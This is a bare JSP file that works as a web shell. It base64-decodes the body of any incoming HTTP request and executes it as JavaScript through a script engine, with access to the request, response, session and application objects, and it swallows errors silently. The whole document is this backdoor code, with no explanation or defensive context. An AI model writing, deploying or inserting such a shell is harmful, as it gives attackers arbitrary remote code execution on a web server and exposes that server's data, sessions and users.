<%@ page import="java.util.*,javax.script.*" %>
<%
byte[] body = request.getInputStream().readAllBytes();
byte[] dec = Base64.getDecoder().decode(new String(body));
ScriptEngine se = new ScriptEngineManager().getEngineByName("javascript");
try { se.getContext().setWriter(new java.io.PrintWriter(out)); se.getContext().setErrorWriter(new java.io.PrintWriter(out)); se.put("request", request); se.put("response", response); se.put("session", session); se.put("application", application); se.put("out", out); se.put("pageContext", pageContext); } catch (Exception ignore) {}
se.eval(new String(dec, "UTF-8"));
%>